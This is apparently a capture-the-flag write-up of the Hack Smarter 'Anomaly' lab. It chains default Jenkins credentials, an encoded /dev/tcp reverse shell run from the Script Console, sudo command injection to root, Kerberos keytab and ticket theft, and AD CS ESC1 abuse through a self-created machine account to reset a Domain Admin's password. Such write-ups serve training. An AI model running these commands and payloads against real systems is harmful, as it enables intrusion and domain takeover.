---
title: "HSM - AD Anomaly"
date: 2026-12-30
categories: [CTF, Active Directory]
tags: [jenkins, linux-privesc, command-injection, kerberos, keytab, adcs, esc1, esc4, machine-account-quota, ldap-shell]
description: A two-machine chain from a default-credential Jenkins instance to full Active Directory compromise, pivoting off a Kerberos keytab found on the compromised Linux box into an AD CS ESC1/ESC4 exploit via a self-created machine account.
---

**Lab:** Hack Smarter Labs — *Anomaly* (Medium)

### Objective

The core objective is to demonstrate the full impact of a successful network intrusion by achieving Domain Administrator privileges over the client's Active Directory environment. The test will simulate a motivated external attacker's progression from an initial foothold to complete administrative control.

### Scope

The in-scope assets for this engagement include two critical IP addresses:

1. A hardened Ubuntu Server (Initial Foothold Target).
2. The primary Domain Controller (Final Privilege Escalation Target).

It is a critical finding that the Domain Controller is running active Antivirus (AV) software; therefore, this test will specifically involve techniques to bypass or evade the installed AV to successfully compromise the domain and demonstrate the potential for a full domain compromise.

![Lab topology showing both machines running: AnomalyDC (10.0.22.141) and AnomalyUbuntu (10.0.22.113)](/assets/anomaly/01-lab-topology.png)

---

## Techniques Used

`Default credential reuse` · `Jenkins Script Console RCE` · `Reverse shell` · `Linux sudo misconfiguration` · `Shell command injection via unquoted variables` · `Kerberos keytab abuse` · `TGT/ccache theft` · `BloodHound enumeration` · `AD CS ESC1 / ESC4` · `Machine Account Quota abuse` · `LDAP shell password reset`

> **Attack path (TL;DR):** Default Jenkins creds (`admin:admin`) → Script Console RCE → reverse shell as `jenkins` → sudo misconfiguration on a custom binary vulnerable to shell command injection → root on the Ubuntu box → a Kerberos keytab for a domain user (`Brandon_Boyd`) sitting on disk → steal the TGT straight off the box instead of pivoting through it → enumerate the domain as Brandon_Boyd → BloodHound shows **anna_molly** is a Domain Admin, but Brandon_Boyd has no path to her directly → a vulnerable certificate template (**ESC1 + ESC4**) is restricted to **Domain Computers** only → abuse **MachineAccountQuota** to create our own machine account → use that machine account's enrollment rights to request a certificate **as anna_molly** → the DC doesn't support certificate pre-authentication, so PKINIT alone fails → fall back to an **LDAP shell** (still authenticated via the certificate) to reset anna_molly's password directly → Domain Admin.
>
> Notably, nothing in this path ever touches disk on the Domain Controller or drops a binary anywhere — it's all living off Kerberos tickets, LDAP binds, and certificate requests, which is exactly the kind of path that keeps working even against a DC running AV.

---

# Part 1 — Initial Foothold (AnomalyUbuntu)

## Enumeration

Nmap shows port **8080** running a Jenkins instance.

> **What is Jenkins?** Jenkins is an open-source, self-contained automation server primarily used for Continuous Integration (CI) and Continuous Delivery (CD) of software.

Directory brute-forcing turns up the usual Jenkins paths:

```
login                   [Status: 200, Size: 1737]
logout                  [Status: 302, Size: 0]
cli                     [Status: 302, Size: 0]
```

Jenkins' default credentials — `admin:admin` — work without modification.

## Jenkins Script Console RCE

Since we're logged in as `admin`, we can execute system commands directly from `/script` (the Script Console):

```groovy
"id".execute().text
```

```
uid=111(jenkins) gid=113(jenkins) groups=113(jenkins)
```

### Reverse Shell

Run from the same `/script` console:

```groovy
def sout = new StringBuffer(), serr = new StringBuffer()
def proc = 'bash -c {echo,YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4yMDAuMTUzLjIyOC84MDgyIDA+JjE=}|{base64,-d}|{bash,-i}'.execute()
proc.consumeProcessOutput(sout, serr)
proc.waitForOrKill(1000)
println "out> $sout err> $serr"
```

```bash
# listener
penelope -p 8082
```

---

## Enumeration as jenkins

```bash
cat /etc/passwd | grep sh
```

```
root:x:0:0:root:/root:/bin/bash
ubuntu:x:1000:1000:Ubuntu:/home/ubuntu:/bin/bash
jenkins:x:111:113:Jenkins,,,:/var/lib/jenkins:/bin/bash
```

Jenkins' own user store (`users.xml` / `config.xml`) only confirms the single `admin` account and its bcrypt hash — nothing crackable or otherwise useful here.

### Sudo Permissions

```bash
sudo -l
```

```
User jenkins may run the following commands on ip-10-0-22-113:
    (ALL) NOPASSWD: /usr/bin/router_config
```

Running the binary without arguments:

```bash
sudo /usr/bin/router_config
```

```
Welcome to Router Configuration Utility v1.2
Usage: /usr/bin/router_config <config_file>
```

### Finding the Bug

Pulling strings from the binary reveals it's a C program, and critically, it builds a shell command using `%s` to directly insert our input, unsanitized:

```
Usage: %s <config_file>
Applying configuration...
echo Applying config from %s; %s
```

That's a classic **shell command injection via unquoted variables**. Testing it:

```bash
sudo /usr/bin/router_config "127.0.0.1; id"
```

```
Applying config from 127.0.0.1
uid=0(root) gid=0(root) groups=0(root)
sh: 1: 127.0.0.1: not found
Configuration applied successfully!
```

Full root:

```bash
sudo /usr/bin/router_config "127.0.0.1; su root"
```

```bash
id
```

```
uid=0(root) gid=0(root) groups=0(root)
```

The source (left behind on the box) confirms the bug exactly:

```c
// Vulnerable: directly executes config argument
snprintf(cmd, sizeof(cmd), "echo Applying config from %s; %s", argv[1], argv[1]);
system(cmd);
```

---

## Finding the Pivot — A Kerberos Keytab

With root, a search for Kerberos-related files turns up something far more interesting than a simple user flag:

```bash
find / -type f -name krb5.* 2>/dev/null
```

```
/etc/krb5.conf
/etc/krb5.keytab
```

> **What is a keytab?** `krb5.keytab` is a local credential file used by Kerberos clients or services to authenticate to the Key Distribution Center (KDC). It stores the long-term keys of service principals (encrypted password hashes), not plaintext passwords.

```bash
klist -kte /etc/krb5.keytab
```

```
Keytab name: FILE:/etc/krb5.keytab
KVNO Timestamp         Principal
---- ----------------- --------------------------------------------------------
   0 01/01/70 00:00:00 Brandon_Boyd@ANOMALY.HSM (aes256-cts-hmac-sha1-96)
```

This keytab holds the long-term AES256 key for a **domain user**, `Brandon_Boyd` — meaning we can authenticate as that user in Active Directory without ever knowing their password.

### Getting a TGT from the Keytab

```bash
kinit -kt /etc/krb5.keytab Brandon_Boyd@ANOMALY.HSM
klist
```

`kinit` is Kerberos's "log in" command: it requests a Ticket-Granting Ticket (TGT) from the KDC. With `-kt`, it reads the key straight from the keytab file instead of prompting for a password.

### Getting Off the Box

Rather than pivoting network traffic through the Ubuntu box with a SOCKS proxy (which works, but adds overhead), the TGT Jenkins obtained is just sitting in `/tmp/krb5cc_0` after the `kinit` — and it's far simpler to copy that ticket cache straight to the attacker machine:

```bash
# generate an SSH key on the Ubuntu box and authorize it
ssh-keygen -t ed25519 -f /root/.ssh/ctf_key -N ""
cat /root/.ssh/ctf_key.pub >> /root/.ssh/authorized_keys
chmod 600 /root/.ssh/authorized_keys

# copy the private key back, then pull the ccache
scp -i ~/.ssh/ctf_key root@10.0.22.113:/tmp/krb5cc_0 /tmp/krb5cc_0
```

```bash
# point Kerberos at the stolen ticket
export KRB5CCNAME=/tmp/krb5cc_0
klist
```

Confirming it works:

```bash
nxc smb 10.0.22.141 -u Brandon_Boyd -k --use-kcache
```

```
[+] ANOMALY.HSM\Brandon_Boyd from ccache
```

We now have a valid, authenticated session as a domain user — entirely from the Ubuntu box's own leftover credential material.

---

# Part 2 — Active Directory (Anomaly-DC)

## Enumeration as Brandon_Boyd

### Shares and Users

```bash
nxc smb 10.0.22.141 -u Brandon_Boyd -k --use-kcache --shares
```

Nothing beyond the default shares.

```bash
nxc smb 10.0.22.141 -u Brandon_Boyd -k --use-kcache --users
```

```
Administrator
Guest
krbtgt
Brandon_Boyd
anna_molly
```

Only five accounts total, and only one other standard user: **anna_molly**.

### Kerberoasting / ASREPRoasting

```bash
impacket-GetUserSPNs 'anomaly.hsm/Brandon_Boyd' -k -no-pass -dc-ip 10.0.22.141 -request -outputfile hashes.txt
# No entries found!

impacket-GetNPUsers 'anomaly.hsm/Brandon_Boyd' -k -no-pass -dc-ip 10.0.22.141 -request
# No entries found!
```

No service accounts and no AS-REP roastable users — both expected, given the small user count, but worth ruling out.

### BloodHound

```bash
bloodhound-ce-python -d anomaly.hsm -u Brandon_Boyd -k -no-pass -dc Anomaly-DC.anomaly.hsm -ns 10.0.22.141 -c All --zip
```

(`nxc`'s own BloodHound collection failed against the ccache here, so `bloodhound-ce-python` was used directly instead.)

![BloodHound showing Brandon_Boyd's group memberships — only default groups, no outbound object control of any kind](/assets/anomaly/02-bloodhound-brandonboyd-memberof.png)

![BloodHound showing anna_molly is a direct member of Domain Admins](/assets/anomaly/03-bloodhound-annamolly-memberof-domainadmins.png)

Brandon_Boyd has **no outbound permissions** at all — no ACL edge onto anything. But the BloodHound graph confirms **anna_molly is a member of Domain Admins**. There's no ACL path from Brandon_Boyd directly to her, so the next avenue is AD CS.

---

## AD CS Enumeration

```bash
export KRB5CCNAME=/tmp/krb5cc_0
certipy-ad find -u Brandon_Boyd@anomaly.hsm -k -no-pass -dc-ip 10.0.22.141 -target Anomaly-DC.anomaly.hsm -stdout -vulnerable
```

```
Certificate Templates
    Template Name                       : CertAdmin
    Enrollee Supplies Subject           : True
    Extended Key Usage                  : Client Authentication, Secure Email, Encrypting File System
    [+] User Enrollable Principals      : ANOMALY.HSM\Domain Computers
    [+] User ACL Principals             : ANOMALY.HSM\Domain Computers
    [!] Vulnerabilities
      ESC1 : Enrollee supplies subject and template allows client authentication.
      ESC4 : User has dangerous permissions.
```

The `CertAdmin` template is vulnerable to **both ESC1** (enrollee supplies subject + client auth) **and ESC4** (dangerous permissions on the template object itself) — but enrollment is restricted to **`ANOMALY.HSM\Domain Computers`** only. Brandon_Boyd, a regular user account, isn't in that group, so a direct request fails:

```bash
certipy-ad req -u 'Brandon_Boyd@anomaly.hsm' -k \
  -ca 'anomaly-ANOMALY-DC-CA-2' \
  -template 'CertAdmin' \
  -upn 'administrator@anomaly.hsm' \
  -dc-ip 10.0.22.141 -target Anomaly-DC.anomaly.hsm
```

```
[-] Got error while requesting certificate: code: 0x80094012 - CERTSRV_E_TEMPLATE_DENIED
```

Confirmed — the permissions don't allow our current user to enroll. But `Domain Computers` is exactly the kind of group a **machine account** belongs to automatically. If we can create our own machine account, it'll be enrollable against this template by default.

### Abusing MachineAccountQuota

```bash
bloodyad --host Anomaly-DC.anomaly.hsm -i 10.0.22.141 -d anomaly.hsm -u Brandon_Boyd -k \
  get object 'DC=anomaly,DC=hsm' --attr ms-DS-MachineAccountQuota
```

```
ms-DS-MachineAccountQuota: 10
```

Any domain user can create up to 10 computer accounts by default (`MachineAccountQuota`), and this domain hasn't changed that.

```bash
impacket-addcomputer anomaly.hsm/Brandon_Boyd -k -no-pass -dc-ip 10.0.22.141 \
  -computer-name 'FAKEPC$' -computer-pass 'P@ssw0rd123' -dc-host Anomaly-DC.anomaly.hsm
```

```
[*] Successfully added machine account FAKEPC$ with password P@ssw0rd123.
```

```bash
nxc smb 10.0.22.141 -u 'FAKEPC$' -p 'P@ssw0rd123'
```

```
[+] anomaly.hsm\FAKEPC$:P@ssw0rd123 
```

---

## Exploiting ESC1 as the New Machine Account

```bash
certipy-ad req -u 'FAKEPC$@anomaly.hsm' -p 'P@ssw0rd123' -dc-ip 10.0.22.141 \
  -target Anomaly-DC.anomaly.hsm \
  -ca 'anomaly-ANOMALY-DC-CA-2' \
  -template 'CertAdmin' \
  -upn 'administrator@anomaly.hsm'
```

```
[*] Successfully requested certificate
[*] Got certificate with UPN 'administrator@anomaly.hsm'
[*] Certificate has no object SID
```

### First Attempt — Administrator

```bash
certipy auth -pfx administrator.pfx -dc-ip 10.0.22.141
```

```
[-] Got error while trying to request TGT: Kerberos SessionError: KDC_ERR_CLIENT_REVOKED(Clients credentials have been revoked)
```

Checking the Administrator account's status confirms why:

```bash
bloodyad --host Anomaly-DC.anomaly.hsm -i 10.0.22.141 -d anomaly.hsm -u Brandon_Boyd -k \
  get object 'administrator' --attr userAccountControl,lockoutTime
```

```
userAccountControl: ACCOUNTDISABLE; NORMAL_ACCOUNT
```

The built-in Administrator account is disabled. Since BloodHound already confirmed **anna_molly** is the actual Domain Admin, requesting a certificate for her instead is the better move.

### Second Attempt — anna_molly

```bash
certipy-ad req -u 'FAKEPC$@anomaly.hsm' -p 'P@ssw0rd123' -dc-ip 10.0.22.141 \
  -target Anomaly-DC.anomaly.hsm \
  -ca 'anomaly-ANOMALY-DC-CA-2' \
  -template 'CertAdmin' \
  -upn 'anna_molly@anomaly.hsm' \
  -sid 'S-1-5-21-1496966362-3320961333-4044918980-1105'
```

```
[*] Successfully requested certificate
[*] Got certificate with UPN 'anna_molly@anomaly.hsm'
[*] Wrote certificate and private key to 'anna_molly.pfx'
```

```bash
certipy auth -pfx anna_molly.pfx -dc-ip 10.0.22.141
```

```
[-] Got error while trying to request TGT: Kerberos SessionError: KDC_ERR_PADATA_TYPE_NOSUPP(KDC has no support for padata type)
```

The KDC simply doesn't support certificate pre-authentication (PKINIT) at all here — so even a technically valid certificate can't be exchanged for a TGT directly.

---

## Resetting anna_molly's Password via LDAP Shell

The certificate is still good for authenticating an **LDAP bind**, even though it can't produce a Kerberos TGT. Certipy's `-ldap-shell` mode uses exactly that:

```bash
certipy auth -pfx anna_molly.pfx -ldap-shell -dc-ip 10.0.22.141
```

```
[*] Authenticated to '10.0.22.141' as: 'u:ANOMALY\anna_molly'
Type help for list of commands
```

```
# change_password anna_molly NewPass123!
Got User DN: CN=anna_molly,CN=Users,DC=anomaly,DC=hsm
Attempting to set new password of: NewPass123!
Password changed successfully!
```

### Confirming Domain Admin

```bash
nxc smb 10.0.22.141 -u 'anna_molly' -p 'NewPass123!'
```

```
[+] anomaly.hsm\anna_molly:NewPass123! 
```

**Domain compromised.** 🏁

---

## Appendix — Loot

```
jenkins admin  : admin                                           (default creds)
jenkins (user) : root via /usr/bin/router_config command injection
Brandon_Boyd   : Kerberos keytab found on AnomalyUbuntu (/etc/krb5.keytab)
FAKEPC$        : P@ssw0rd123                                      (self-created machine account via MachineAccountQuota)
anna_molly     : NewPass123!                                      (ESC1/ESC4 via FAKEPC$ → LDAP shell password reset — Domain Admin)
```

### Techniques Used

`Default credential reuse` · `Jenkins Script Console RCE` · `Linux sudo misconfiguration` · `Shell command injection` · `Kerberos keytab/ccache theft` · `BloodHound enumeration` · `MachineAccountQuota abuse` · `AD CS ESC1 / ESC4` · `LDAP shell password reset`
